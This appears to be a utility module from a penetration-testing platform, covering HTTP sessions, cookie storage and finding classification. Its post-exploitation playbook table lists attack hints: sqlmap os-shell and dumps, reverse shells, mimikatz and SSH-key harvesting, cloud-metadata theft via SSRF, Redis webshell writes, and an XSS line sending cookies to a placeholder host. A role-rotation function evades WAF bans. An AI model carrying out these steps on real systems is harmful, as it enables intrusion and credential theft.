# -*- coding: utf-8 -*-
# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (c) 2026 VULNCLAW Authors (see README & LICENSE)
# This file is part of VULNCLAW / pentest_platform.
# Licensed under GNU Affero General Public License v3.0 or later.

# core/utils.py
"""
通用工具函数合集（名实对照：utils 覆盖面较广，勿以「精简版」判断能力范围）。

含 HTTP 请求（async_get）、攻击 URL 构造与还原（build_attack_url /
restore_original_url），以及响应解析、编码、指纹等各类辅助函数；按函数名检索职责。
"""
import os
import sys
import json
import time
import random
import asyncio
import hashlib
import aiohttp
import shutil
import socket
import re
import contextvars
import platform
import urllib.parse
import weakref
from pathlib import Path
from contextlib import asynccontextmanager
from functools import lru_cache
from yarl import URL

from vulnclaw.core.settings import settings, PROJECT_CACHE_DIR
from vulnclaw.core.logger import audit_suppressed, logger
from typing import Any, Dict, List, Optional, Tuple, Union

MAX_RESPONSE_SIZE = settings.max_response_size_mb * 1024 * 1024

_READ_CHUNK = 65536


class _CIHeaders(dict):
    """大小写不敏感的 header 映射（**仍然是 `dict` 的子类**）。

    事故（2026-11-04 真实靶场跑批发现）：`_read_response` 里 `dict(resp.headers)`
    把 aiohttp 的 ``CIMultiDict``（大小写不敏感）降级成普通 dict。服务端若按 HTTP/1.1
    惯例发**小写**的 ``location:``，则 ``headers.get('Location')`` **恒空** ⇒
    开放重定向引擎拿着一个真 302 却读不到 Location，只能落进
    ``http_engines.py:556`` 的兜底分支：``severity='Low'``，
    ``evidence='响应状态码 302，但 Location 头为空'``。

    实测（``_runtime_cache/tmp/ffr_header_case.json``，Google firing range 三个真实
    302 端点，curl 侧确认响应头原文就是小写）：
        header_keys = ["Alt-Svc","Content-Length","content-type","date",
                       "location","server","x-cloud-trace-context"]
        Location_exact = null      # 用原写法取不到
        location_lower = "http://evil.com"
    同病根的全库读取点 39 处，其中 ``Location`` 9 处、``Set-Cookie`` 6 处。

    为什么是 ``dict`` 子类而不是 ``UserDict``：下游有 80 处
    ``isinstance(resp[2], dict)`` 判据，含 ``tests/test_vulnspec.py:88`` 的硬断言与
    ``core/vulnspec/runner.py:956`` 的显式报错分支；``UserDict`` 是 ``MutableMapping``
    包装、**不是** ``dict`` 的子类 ⇒ 换成它会把这些点全部打断。

    为什么不覆写 ``__eq__``：``tests/test_http_dedup_replay.py:230`` 断言
    ``_dedup_replay(...) == (200, "b4", {})``；只靠 ``dict.__eq__`` 按内容比较才成立。

    存储保留**原始键**（``dict`` 的键视图与 ``.items()`` 不变，归档
    ``_archive_sanitize_headers`` 零改动），查找时再按小写索引兜底。
    """

    def __init__(self, *args, **kwargs):
        super().__init__(*args, **kwargs)
        self._reindex()

    def _reindex(self) -> None:
        self._lower = {str(k).lower(): k for k in super().keys()}

    def _resolve(self, key):
        if not isinstance(key, str):
            return key
        if super().__contains__(key):
            return key
        lower = getattr(self, "_lower", None)
        if lower is None:
            return key
        return lower.get(key.lower(), key)

    def __getitem__(self, key):
        return super().__getitem__(self._resolve(key))

    def get(self, key, default=None):
        try:
            return self[key]
        except KeyError:
            return default

    def __contains__(self, key):
        return super().__contains__(self._resolve(key))

    def __setitem__(self, key, value):
        super().__setitem__(key, value)
        if isinstance(key, str):
            if getattr(self, "_lower", None) is None:
                self._lower = {}
            self._lower[key.lower()] = key

    def __delitem__(self, key):
        resolved = self._resolve(key)
        super().__delitem__(resolved)
        if isinstance(resolved, str) and getattr(self, "_lower", None):
            self._lower.pop(resolved.lower(), None)

    def setdefault(self, key, default=None):
        if key in self:
            return self[key]
        self[key] = default
        return default

    def pop(self, key, *args):
        try:
            return dict.pop(self, self._resolve(key))
        except KeyError:
            if args:
                return args[0]
            raise

    def update(self, *args, **kwargs):
        super().update(*args, **kwargs)
        self._reindex()


_SHARED_SESSION: Optional[aiohttp.ClientSession] = None
_SHARED_SESSION_LOCK = asyncio.Lock()
_LAST_TARGET: Optional[str] = None

# Incident background: 'cut target' of `close_shared_session()` and `get_shared_session(target=…`
#
_SHARED_SESSION_LEASES = 0
_SESSION_LEASE_LOCK = asyncio.Lock()
_PENDING_CLOSE_SESSIONS: "list[aiohttp.ClientSession]" = []


# Characters not allowed in filenames (Windows most strict: includes path separators, drive letters, reserved characters)
_UNSAFE_FILENAME_CHARS = ('/', '\\', ':', '*', '?', '"', '<', '>', '|')


def validate_safe_filename_fragment(name: str, *, field: str = "name") -> str:
    """校验 `name` 是**安全文件名片段**（fail-closed），否则抛 ValueError。

    2026-10-03 提取为共享工具。此前同一份校验被内联复制在
    `core/mcp_server.py:1651`（`finding.review` 的 P0-4 修复）与
    `code/repo_manager.py::_extract_repo_name`（`..` 逃逸致rmtree 越界删除）两处，
    而 `dashboard/server.py::_load_report` **漏了**——`reports_dir / scan_id`
    直接拼用户可控的 `scan_id`（HTTP 端点可达，且**默认配置**回环绑定+无 token
    即可触发）⇒ 实测 `scan_id="../../../../etc/passwd"` 可读任意文件。
    复制粘贴式的校验必然漏一处，故收敛为唯一函数。

    规则：非空、不含路径分隔符/盘符/`..`/Windows 保留字符、首尾无空白。
    Windows 保留设备名（CON/NUL/COM1…）一并拒绝——它们即使带扩展名也不可创建。
    """
    if not name or name.strip() != name or any(c in name for c in _UNSAFE_FILENAME_CHARS) \
            or ".." in name:
        raise ValueError(
            f"{field} 含非法字符（禁止路径分隔符/盘符/'..'/首尾空白），只允许字母数字与短横/下划线")
    stem = name.split(".")[0].upper()
    if stem in {"CON", "PRN", "AUX", "NUL"} or re.fullmatch(r"(COM|LPT)[1-9]", stem):
        raise ValueError(f"{field} 是 Windows 保留设备名: {name!r}")
    return name


async def kill_subprocess_on_timeout(process) -> None:
    """超时后**终止并回收**子进程（`asyncio.wait_for` 不会替你做这件事）。

    2026-10-03 新增。事故链：`await asyncio.wait_for(process.communicate(), t)`
    超时只抛 `TimeoutError`，**它既不 kill 也不 wait 由调用方创建的进程** ⇒
    ① 子进程继续在后台跑（孤儿进程，大仓库扫描时占 CPU/内存）；
    ② 它**仍持有输出文件句柄** ⇒ 调用方 `finally` 里的 `os.unlink` /
    `shutil.rmtree` 在 **Windows 上必然失败**（`WinError 32` / 静默失败）
    ⇒ 临时目录逐轮泄漏；且 semgrep 适配器里那个 `PermissionError` 会在
    `finally` 中**替换掉**原本要抛的 `TimeoutError`，把真实原因掩盖成
    "权限错误"，排障方向被带偏。

    必须 `kill()` 后再 `await wait()`：不 wait 的话句柄可能仍未释放，
    清理依旧失败。整段对已退出进程幂等。
    """
    if process is None or process.returncode is not None:
        return
    try:
        process.kill()
    except (ProcessLookupError, OSError):
        pass
    try:
        await process.wait()
    except Exception:  # noqa: BLE001 - Failure to recycle must not be thrown up (this is timeout cleanup path)
        audit_suppressed()


@asynccontextmanager
async def shared_session_lease(target: Optional[str] = None):
    """共享会话的**租约**用法（取代"get完再在 finally 里 close"）。

    只有最后一个租约释放时才真正关闭会话。用于"长耗时后台任务 + 短请求"
    混跑的场景（MCP 正是如此），避免短请求把长任务的会话关掉。
    """
    global _SHARED_SESSION_LEASES
    async with _SESSION_LEASE_LOCK:
        _SHARED_SESSION_LEASES += 1
    try:
        yield await get_shared_session(target)
    finally:
        async with _SESSION_LEASE_LOCK:
            _SHARED_SESSION_LEASES = max(0, _SHARED_SESSION_LEASES - 1)
            last = _SHARED_SESSION_LEASES == 0
        if last:
            await close_shared_session()


async def _close_if_unleased(session) -> None:
    """仅在**无活跃租约**时关闭；否则记账，等租约归零后由 release 收尾。"""
    global _PENDING_CLOSE_SESSIONS
    if session is None or session.closed:
        return
    if _SHARED_SESSION_LEASES > 0:
        _PENDING_CLOSE_SESSIONS.append(session)
        return
    try:
        await session.close()
    except Exception:  # noqa: BLE001 - Failure to close session must not be thrown out (final path)
        audit_suppressed()

_VULN_CATEGORY_RULES = (
    ('xss', 'xss'),
    ('sqli', 'sqli'), ('sql注入', 'sqli'),
    ('ssti', 'ssti'), ('模板', 'ssti'), ('el_injection', 'ssti'), ('ssi', 'ssti'),
    ('lfi', 'lfi'), ('path_traversal', 'lfi'), ('traversal', 'lfi'),
    ('文件包含', 'lfi'), ('file_include', 'lfi'),
    ('cmdi', 'cmdi'), ('command', 'cmdi'), ('rce', 'cmdi'), ('命令', 'cmdi'),
    ('nosql', 'nosql'),
    ('ldap', 'ldap'),
    ('ssrf', 'ssrf'),
    ('xxe', 'xxe'),
    ('deser', 'deser'), ('反序列化', 'deser'), ('fastjson', 'deser'), ('jackson', 'deser'),
    ('redirect', 'redirect'), ('开放重定向', 'redirect'),
    ('cors', 'cors'),
    ('leak', 'info'), ('泄露', 'info'), ('info', 'info'),
    ('idor', 'idor'), ('越权', 'idor'),
    ('jwt', 'jwt'),
    ('file_upload', 'file_upload'), ('上传', 'file_upload'),
    ('ognl', 'ognl'), ('struts', 'ognl'), ('spel', 'ognl'),
)


def vuln_category(name: str) -> str:
    """将引擎名/漏洞类型归到粗略大类，供早停时不跨类互相阻塞。"""
    n = (name or '').lower()
    for needle, cat in _VULN_CATEGORY_RULES:
        if needle in n:
            return cat
    return 'misc'


# ============================================================
# ============================================================
# finding["post_exploit"] = {"template": ..., "steps": [...]}。
#
_RISK_READ, _RISK_EXECUTE, _RISK_PERSIST = "read", "execute", "persist"

_POST_EXPLOIT_PLAYBOOKS: List[Tuple[Tuple[str, ...], str, List[Dict[str, str]]]] = (
    (
        ("sqli", "sql注入", "sql_injection"),
        "sqli_post_exploit",
        (
            {"action": "数据提取：枚举库/表/列并 dump 关键表（users/creds 优先）",
             "tool_hint": "sqlmap --dump -T users -D webapp；手工 union/select 分页",
             "risk": _RISK_READ},
            {"action": "写文件落点探测：secure_file_priv 允许时导出文件验证可写目录",
             "tool_hint": "sqlmap --file-write/--file-dest；SELECT ... INTO OUTFILE",
             "risk": _RISK_PERSIST},
            {"action": "os-shell 评估：确认 DBA 权限与堆叠查询后获取命令执行",
             "tool_hint": "sqlmap --os-shell；xp_cmdshell（MSSQL）",
             "risk": _RISK_EXECUTE},
            {"action": "留证：导出 dump 样本与命令回显截图，标注影响面",
             "tool_hint": "sqlmap --dump 输出存档；证据目录 _runtime_cache/evidence/",
             "risk": _RISK_PERSIST},
        ),
    ),
    (
        ("lfi", "文件包含", "path_traversal", "traversal", "目录穿越"),
        "lfi_post_exploit",
        (
            {"action": "敏感文件清单逐项拉取：win.ini / boot.ini / /etc/passwd / "
                      "/etc/shadow（权限允许时）",
             "tool_hint": "ffuf + LFI 字典；curl 逐项验证",
             "risk": _RISK_READ},
            {"action": "日志投毒链验证：User-Agent 写入 access.log 后包含日志文件",
             "tool_hint": "nc/curl 注入 UA + LFI 点读 /var/log/apache2/access.log",
             "risk": _RISK_PERSIST},
            {"action": "php://filter 链读取源码：base64 编码绕过执行限制",
             "tool_hint": "php://filter/convert.base64-encode/resource=index.php",
             "risk": _RISK_READ},
            {"action": "会话/配置文件读取：session save path 与应用配置定位凭据",
             "tool_hint": "LFI 点读 /var/lib/php/sessions/sess_*、config.php",
             "risk": _RISK_READ},
        ),
    ),
    (
        ("rce", "命令注入", "cmdi", "command", "代码执行", "反序列化", "deser", "ssti"),
        "rce_post_exploit",
        (
            {"action": "反弹 shell 候选生成：按目标环境备 bash/python/nc/powershell 变体",
             "tool_hint": "revshells 生成器；nc -lvnp PORT 监听待命（仅演练时启用）",
             "risk": _RISK_EXECUTE},
            {"action": "内网存活探测：对同网段常见网关/网段做 ICMP/端口探活",
             "tool_hint": "fping 192.168.x.0/24；nmap -sn；以 webshell 所在主机为跳板",
             "risk": _RISK_READ},
            {"action": "凭据搜集：抓取内存凭据、配置文件、history 与密钥文件",
             "tool_hint": "mimikatz（Windows 域内）/ ls -la ~/.ssh / env / cat *.conf",
             "risk": _RISK_READ},
            {"action": "持久化评估（报告口径）：列出可用的计划任务/服务/密钥落点",
             "tool_hint": "schtasks / crontab -l / systemd unit 检查（仅记录，不落盘）",
             "risk": _RISK_PERSIST},
        ),
    ),
    (
        ("ssrf", "url跳转", "url_fetch"),
        "ssrf_post_exploit",
        (
            {"action": "内网端口探测：借 SSRF 点扫 127.0.0.1 与内网常见端口",
             "tool_hint": "gopher://ssrf-map；dict://127.0.0.1:6379/info",
             "risk": _RISK_READ},
            {"action": "云元数据读取：169.254.169.254 凭据/实例身份获取",
             "tool_hint": "curl http://169.254.169.254/latest/meta-data/；SSRF+302 跳转绕过",
             "risk": _RISK_READ},
            {"action": "Redis 未授权验证：6379 未授权时尝试写 crontab/webshell 落点评估",
             "tool_hint": "gopherus 生成 gopher payload；redis-cli -h 内网IP",
             "risk": _RISK_EXECUTE},
            {"action": "内网服务指纹：对开放端口做 http banner 识别，定位下一跳",
             "tool_hint": "SSRF 点 + file:///proc/net/tcp；nmap 内网段",
             "risk": _RISK_READ},
        ),
    ),
    (
        ("idor", "越权", "unauthorized", "authz", "权限"),
        "idor_post_exploit",
        (
            {"action": "横向 ID 遍历采样：替换 user_id/order_id 确认可访问他人数据",
             "tool_hint": "多角色矩阵脚本遍历 id=1..N（限采样 20 条）",
             "risk": _RISK_READ},
            {"action": "权限矩阵采样：多角色账号 × 关键接口交叉比对（admin/普通/游客）",
             "tool_hint": "矩阵脚本对比 200/403 差异；记录越权接口清单",
             "risk": _RISK_READ},
            {"action": "敏感数据影响面评估：统计可越权读取的字段类型（PII/订单/凭据）",
             "tool_hint": "响应体 diff 脚本；导出样本脱敏后留证",
             "risk": _RISK_PERSIST},
        ),
    ),
    (
        ("xss", "跨站脚本", "dom_xss", "html_injection"),
        "xss_post_exploit",
        (
            {"action": "会话劫持验证：确认 cookie 无 HttpOnly 后用 payload 读取会话",
             "tool_hint": "document.location='//OAST/?c='+document.cookie；Firefox 接管复现",
             "risk": _RISK_EXECUTE},
            {"action": "打点建议：演练环境部署 beacon 记录命中（生产仅输出建议）",
             "tool_hint": "自建 XSS 平台 / blueprint；payload 带 X-Ref 标记便于溯源",
             "risk": _RISK_PERSIST},
            {"action": "keylogger/钓鱼场景评估（报告口径）：记录可行性与影响",
             "tool_hint": "keylogger payload 本地验证；截图留证",
             "risk": _RISK_PERSIST},
        ),
    ),
)

_DEFAULT_PLAYBOOK_STEPS: List[Dict[str, str]] = (
    {"action": "复核：换请求形态（GET/POST/编码变体）二次验证漏洞稳定性",
     "tool_hint": "curl 重放 + http.probe 原语；对比响应差异",
     "risk": _RISK_READ},
    {"action": "扩散：同类参数/端点批量探测，确认影响范围",
     "tool_hint": "active_scan 扫全站同型参数；记录命中清单",
     "risk": _RISK_READ},
    {"action": "留证：归档请求/响应原文与截图，写明业务影响",
     "tool_hint": "证据目录 _runtime_cache/evidence/；报告模板引用",
     "risk": _RISK_PERSIST},
)


def _playbook_for_type(vuln_type: str) -> Tuple[str, List[Dict[str, str]]]:
    """按 type 关键词查 playbook 表；未命中回默认模板。纯查表，无副作用。"""
    n = (vuln_type or "").lower()
    for needles, name, steps in _POST_EXPLOIT_PLAYBOOKS:
        for needle in needles:
            if needle in n:
                return name, list(steps)
    return "default_post_exploit", list(_DEFAULT_PLAYBOOK_STEPS)


def attach_post_exploit_playbook(finding: Dict) -> Dict:
    """为（已确认的）finding 附加后渗透行动卡：finding["post_exploit"]。

    纯内存计划产出 —— 不执行任何动作、不发请求、不写盘。按 finding["type"]
    关键词从 _POST_EXPLOIT_PLAYBOOKS 数据表分派模板；非 dict / 异常输入
    一律走默认模板或原样返回，绝不抛异常（调用方 fail-open 接线的前提）。

    Returns:
        传入的 finding 本身（便于内联调用）；成功时新增
        finding["post_exploit"] = {"template": <模板名>, "steps": [...]}，
        每步为 {"action", "tool_hint", "risk"}（risk ∈ read/execute/persist）。
    """
    try:
        if not isinstance(finding, dict):
            return finding
        if "post_exploit" in finding:
            return finding
        template, steps = _playbook_for_type(str(finding.get("type") or ""))
        finding["post_exploit"] = {"template": template, "steps": steps}
    except Exception:  # noqa: BLE001 - Failure in action card generation must not affect finding entity
        audit_suppressed()
    return finding

# ============================================================
# ============================================================
_BROWSER_FP_HEADERS = {
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Sec-CH-UA": '"Chromium";v="121", "Not(A:Brand";v="24", "Google Chrome";v="121"',
    "Sec-CH-UA-Mobile": "?0",
    "Sec-CH-UA-Platform": '"Windows"',
    "Priority": "u=0, i",
}


def _enrich_browser_fingerprint(headers: dict, url: str) -> None:
    """setdefault 补齐浏览器指纹头；并动态设同源 Referer（真实浏览器行为）。

    只在 key 缺失时补，绝不覆盖调用方已显式指定的头（如 API 请求自身的 Accept）。
    """
    for k, v in _BROWSER_FP_HEADERS.items():
        headers.setdefault(k, v)
    try:
        _o = urllib.parse.urlparse(url or "")
        if _o.scheme and _o.netloc:
            headers.setdefault("Referer", f"{_o.scheme}://{_o.netloc}/")
    except Exception:  # noqa: BLE001 - Failure in fingerprint completion must not affect request
        pass


_identity_rot_idx = 0


def rotate_shared_identity() -> None:
    """429 时尽量切到另一个已登录角色（user1/user2…），让 WAF 见到的来源身份变化，
    逃避按单账户累积的限流/封禁。最佳努力：角色 <2 或任何异常都静默 no-op。

    注意：仅影响下次启动的扫描（当前运行进程已加载模块，不受本文件改动影响）。
    """
    global _identity_rot_idx
    try:
        from vulnclaw.core.auth.session_manager import get_session_manager
        sm = get_session_manager()
        roles = list(sm.sessions.keys())
        if len(roles) < 2:
            return
        _identity_rot_idx = (_identity_rot_idx + 1) % len(roles)
        nxt = roles[_identity_rot_idx]
        sm.apply_role_to_shared_session(_SHARED_SESSION, nxt)
    except Exception:  # noqa: BLE001 - Failure in rotation must not affect main process
        pass


# ============================================================
# ============================================================
try:
    import portalocker
    HAS_PORTALOCKER = True
except ImportError:
    HAS_PORTALOCKER = False
    logger.debug("⚠️ portalocker 未安装，文件写入无跨进程锁保护。安装: pip install portalocker")


# ============================================================
# ============================================================
COOKIE_DIR = Path(PROJECT_CACHE_DIR) / "cookies"

def _get_cookie_file_path(domain: str) -> Path:
    """获取目标专属的 Cookie 文件路径"""
    COOKIE_DIR.mkdir(parents=True, exist_ok=True)
    return COOKIE_DIR / f"{domain}.json"


# ============================================================
# ============================================================
# Or keep plaintext if encryption fails (compatibility first), with caller logging the hint.
_COOKIE_ENVELOPE_KEY = "__vulnclaw_encrypted__"


def _dpapi(data: bytes, protect: bool) -> Optional[bytes]:
    """Windows DPAPI 加/解密（当前用户范围）；非 Windows/失败返回 None。"""
    if platform.system() != "Windows":
        return None
    try:
        import ctypes
        from ctypes import wintypes

        class _BLOB(ctypes.Structure):
            _fields_ = [("cbData", wintypes.DWORD),
                        ("pbData", ctypes.POINTER(ctypes.c_char))]

        crypt32 = ctypes.windll.crypt32
        kernel32 = ctypes.windll.kernel32
        _buf = ctypes.create_string_buffer(data, len(data))
        blob_in = _BLOB(len(data), ctypes.cast(_buf, ctypes.POINTER(ctypes.c_char)))
        blob_out = _BLOB()
        _fn = crypt32.CryptProtectData if protect else crypt32.CryptUnprotectData
        if not _fn(ctypes.byref(blob_in), None, None, None, None, 0,
                   ctypes.byref(blob_out)):
            return None
        try:
            return ctypes.string_at(blob_out.pbData, blob_out.cbData)
        finally:
            kernel32.LocalFree(blob_out.pbData)
    except Exception:  # noqa: BLE001
        return None


_COOKIE_KEY_FILE = ".vulnclaw_cookie.key"


def _cookie_key_path() -> Path:
    """跨平台 Fernet 密钥文件路径（与 cookie 同目录）。"""
    COOKIE_DIR.mkdir(parents=True, exist_ok=True)
    return COOKIE_DIR / _COOKIE_KEY_FILE


def _get_fernet():
    """取 Fernet 实例 —— **非 Windows** 的 cookie 加密后端。失败一律返回 None ⇒ 降级明文。

    · 密钥首次使用时随机生成并落盘；尽力收紧权限（POSIX 0600；Windows 的 chmod 语义有限，
      仅尽力而为）。
    · ⚠️ 密钥文件丢失 = 已加密 cookie 不可恢复（与 DPAPI 换用户同理），属预期取舍。
    · 依赖 `cryptography`；未安装/失败返回 None，**绝不硬失败**。
    """
    try:
        from cryptography.fernet import Fernet
    except Exception:  # noqa: BLE001
        logger.debug("suppressed exception (cookie fernet import)")
        return None
    path = _cookie_key_path()
    try:
        if path.exists():
            key = path.read_bytes().strip()
        else:
            key = Fernet.generate_key()
            fd = os.open(str(path), os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
            try:
                os.write(fd, key)
            finally:
                os.close(fd)
        try:
            if os.name == "posix":
                os.chmod(path, 0o600)
        except Exception:  # noqa: BLE001
            pass
        return Fernet(key)
    except Exception as exc:  # noqa: BLE001
        logger.debug(f"Cookie 加密密钥不可用（降级明文）: {exc}")
        return None


def encode_cookie_store(data: Dict) -> Dict:
    """把 cookie 字典编码为落盘形态。

    优先级：Windows DPAPI → 跨平台 Fernet（开关 `settings.cookie_store_encrypt`）→ 明文。
    Fernet 与 DPAPI **复用同一个** `__vulnclaw_encrypted__` 信封 ⇒ 解码侧无需区分平台。
    """
    try:
        import base64
        raw = json.dumps(data, ensure_ascii=False).encode("utf-8")
        sealed = _dpapi(raw, protect=True)
        if sealed:
            return {_COOKIE_ENVELOPE_KEY: base64.b64encode(sealed).decode("ascii")}
        if settings.cookie_store_encrypt:
            f = _get_fernet()
            if f is not None:
                return {_COOKIE_ENVELOPE_KEY: base64.b64encode(f.encrypt(raw)).decode("ascii")}
    except Exception:  # noqa: BLE001
        logger.debug("suppressed exception (cookie encrypt)")
    return data


def decode_cookie_store(data) -> Dict:
    """解码落盘 cookie 形态：密文信封自动解密；明文（历史/降级）原样返回。

    解密按 ① DPAPI → ② Fernet 顺序尝试。**注意 ② 不受开关控制**：否则一旦把开关关掉，
    历史密文会立刻解不开 ⇒ 返回 {} ⇒ **登录态全丢**（不可逆），故解密永远两条路都试。
    """
    if not isinstance(data, dict):
        return {}
    sealed = data.get(_COOKIE_ENVELOPE_KEY)
    if not isinstance(sealed, str) or len(data) != 1:
        return data
    try:
        import base64
        blob = base64.b64decode(sealed)
    except Exception as e:  # noqa: BLE001
        logger.warning(f"⚠️ Cookie 密文解析失败（base64）: {e}")
        return {}
    raw = _dpapi(blob, protect=False)
    if raw is None:
        f = _get_fernet()
        if f is not None:
            try:
                raw = f.decrypt(blob)
            except Exception:  # noqa: BLE001 - It may be a DPAPI cipher text, report it to the unified alarm below
                raw = None
    if raw is None:
        logger.warning("⚠️ Cookie 密文解密失败（非本机/非当前用户/密钥丢失？），忽略该文件")
        return {}
    try:
        parsed = json.loads(raw.decode("utf-8"))
        return parsed if isinstance(parsed, dict) else {}
    except Exception as e:  # noqa: BLE001
        logger.warning(f"⚠️ Cookie 密文解析失败: {e}")
        return {}


def _atomic_write_json(file_path: Path, data: Dict) -> bool:
    """原子写入 JSON 文件：先写 .tmp，再 rename；自动创建备份。"""
    try:
        tmp_path = file_path.with_name(f"{file_path.name}.{os.getpid()}.tmp")
        bak_path = file_path.with_suffix('.json.bak')
        if file_path.exists():
            try:
                shutil.copy2(file_path, bak_path)
            except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt main process
                audit_suppressed()
        with open(tmp_path, 'w', encoding='utf-8') as f:
            if HAS_PORTALOCKER:
                try:
                    portalocker.lock(f, portalocker.LOCK_EX)
                    json.dump(data, f, indent=2, ensure_ascii=False)
                    f.flush()
                    os.fsync(f.fileno())
                    portalocker.unlock(f)
                except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt main process
                    try:
                        f.flush()
                        os.fsync(f.fileno())
                    except Exception:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
                        audit_suppressed()
            else:
                json.dump(data, f, indent=2, ensure_ascii=False)
                f.flush()
                os.fsync(f.fileno())
        tmp_path.replace(file_path)
        return True
    except Exception as e:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
        logger.error(f"原子写入失败: {e}")
        try:
            bak_path = Path(str(file_path) + '.bak') if file_path.suffix != '.bak' else file_path.with_suffix('.json.bak')
            if bak_path.exists():
                shutil.copy2(bak_path, file_path)
        except Exception:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
            audit_suppressed()
        return False


# ============================================================
# ============================================================
#:
#: `(0, "[REQUEST-FAILED] Network error: Event loop is closed", {})`
#: ⇒ all calls silently fail from the second invocation on. Repro script output:
#:    CALL1 (200, 'alive', {...})
#:    CALL2 (0, '[REQUEST-FAILED] Network error: Event loop is closed', {})
#:
_SESSION_LOOP: "object | None" = None


def _session_loop_alive(session) -> bool:
    """会话所绑定的 loop 是否仍是**当前正在运行**的那个（不是则必须重建）。"""
    try:
        loop = _SESSION_LOOP
        if loop is None:
            return True
        if getattr(loop, "is_closed", lambda: False)():
            return False
        try:
            cur = asyncio.get_running_loop()
        except RuntimeError:
            return False
        return cur is loop
    except Exception:  # noqa: BLE001 - decision functions must not raise; failures must not block (preserve old behavior)
        return True


async def get_shared_session(target: Optional[str] = None) -> aiohttp.ClientSession:
    """创建或返回共享的 aiohttp ClientSession，支持动态更新Cookie。

    性能优化（瓶颈2）：
      - 默认 fast-path：_SHARED_SESSION 已就绪且 target 未变化 -> 无锁直返，
        避免每条 HTTP 调用都串行排队在同一个 asyncio.Lock 上。
      - 懒初始化 / 切 target / 会话关闭：在 lock 保护内双检后再操作，
        保证并发下仍只生成一个 ClientSession。
      - connector 使用更大的 TCP 连接池 & keepalive 复用，避免每次握手。
    """
    global _SHARED_SESSION, _LAST_TARGET

    # when reuse_shared_session=False, forbid session reuse: close and clear, force a new session each time
    if not settings.reuse_shared_session and _SHARED_SESSION is not None:
        if not _SHARED_SESSION.closed:
            await _SHARED_SESSION.close()
        _SHARED_SESSION = None
        _LAST_TARGET = None

    if (
        target is None
        and _SHARED_SESSION is not None
        and not _SHARED_SESSION.closed
        and _session_loop_alive(_SHARED_SESSION)
    ):
        return _SHARED_SESSION

    async with _SHARED_SESSION_LOCK:
        # referenced crawlers/iterative explorers all poisoned-muted; two spellings of a URL must count as one target
        _norm_t = lambda u: (u or "").rstrip("/")  # noqa: E731
        if (
            target
            and _norm_t(target) != _norm_t(_LAST_TARGET)
            and _SHARED_SESSION is not None
        ):
            await _close_if_unleased(_SHARED_SESSION)
            _SHARED_SESSION = None
            _LAST_TARGET = None

        if (
            _SHARED_SESSION is None
            or _SHARED_SESSION.closed
            or not _session_loop_alive(_SHARED_SESSION)
        ):
            connector = aiohttp.TCPConnector(
                ssl=False,
                limit=settings.http_pool_limit,
                limit_per_host=settings.http_pool_limit_per_host,
                ttl_dns_cache=settings.http_dns_cache_ttl,
                force_close=False,
                keepalive_timeout=settings.http_keepalive_timeout,
            )
            timeout = aiohttp.ClientTimeout(total=settings.timeout, connect=settings.http_connect_timeout)
            _SHARED_SESSION = aiohttp.ClientSession(
                connector=connector,
                timeout=timeout,
                headers={"User-Agent": settings.user_agent, **(settings.extra_headers or {})},
                # 2026-11-23：trust_env 接线——设 HTTP_PROXY/HTTPS_PROXY 环境变量即可让
                # 扫描流量原生过代理（ZAP 8092 / mitmdump），复核从"重放式"升级"全程在线式"；
                # 不设环境变量 ⇒ 行为与从前完全一致（直连）。
                trust_env=True,
            )
            global _SESSION_LOOP
            try:
                _SESSION_LOOP = asyncio.get_running_loop()
            except RuntimeError:
                _SESSION_LOOP = None
            register_session(_SHARED_SESSION)
            _LAST_TARGET = target
            await _load_and_filter_cookies(_SHARED_SESSION, target)
        elif target and _norm_t(target) != _norm_t(_LAST_TARGET):
            _LAST_TARGET = target
            _SHARED_SESSION.cookie_jar.clear()
            reset_http_budget()
            await _load_and_filter_cookies(_SHARED_SESSION, target)

        return _SHARED_SESSION


async def _load_and_filter_cookies(session: aiohttp.ClientSession, target: Optional[str] = None):
    """加载并过滤 Cookie - 增强容错"""
    if not target:
        return

    parsed = urllib.parse.urlparse(target)
    host = parsed.hostname
    if not host:
        return
    if host.startswith('www.'):
        host = host[4:]

    cookie_file = _get_cookie_file_path(host)

    if not cookie_file.exists():
        fallback_parts = host.split(".")
        for i in range(1, len(fallback_parts)):
            parent = ".".join(fallback_parts[i:])
            parent_file = _get_cookie_file_path(parent)
            if parent_file.exists():
                cookie_file = parent_file
                logger.info(f"📂 目标 Cookie 文件不存在，回退到父域名文件: {parent}")
                break


    if not cookie_file.exists():
        return

    try:
        with open(cookie_file, 'r', encoding='utf-8') as f:
            if HAS_PORTALOCKER:
                portalocker.lock(f, portalocker.LOCK_SH)
                data = json.load(f)
                portalocker.unlock(f)
            else:
                data = json.load(f)
        data = decode_cookie_store(data)
    except json.JSONDecodeError as e:
        logger.warning(f"⚠️ Cookie 文件损坏: {cookie_file} - {e}，尝试恢复备份...")
        backup_file = cookie_file.with_suffix('.json.bak')
        if backup_file.exists():
            try:
                with open(backup_file, 'r', encoding='utf-8') as f:
                    if HAS_PORTALOCKER:
                        portalocker.lock(f, portalocker.LOCK_SH)
                        data = json.load(f)
                        portalocker.unlock(f)
                    else:
                        data = json.load(f)
                data = decode_cookie_store(data)
                logger.info(f"✅ 从备份恢复 Cookie: {backup_file}")
                _atomic_write_json(cookie_file, encode_cookie_store(data))
            except Exception as e2:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
                logger.warning(f"⚠️ 备份恢复失败: {e2}")
                return
        else:
            return
    except Exception as e:  # noqa: BLE001 - T15: fault-tolerance path; single-point failures must not abort the main flow
        logger.warning(f"⚠️ 读取 Cookie 文件失败: {e}，跳过")
        return

    injected_count = 0
    auth_candidates = {}
    for domain, cookies in data.items():
        # not a domain -- skip; otherwise it's treated as a host, injecting two fake cookies and being counted
        if str(domain).startswith("_"):
            continue
        # tolerate dirty data: cookies must be a {name: value} object; historical files once contained
        if not isinstance(cookies, dict):
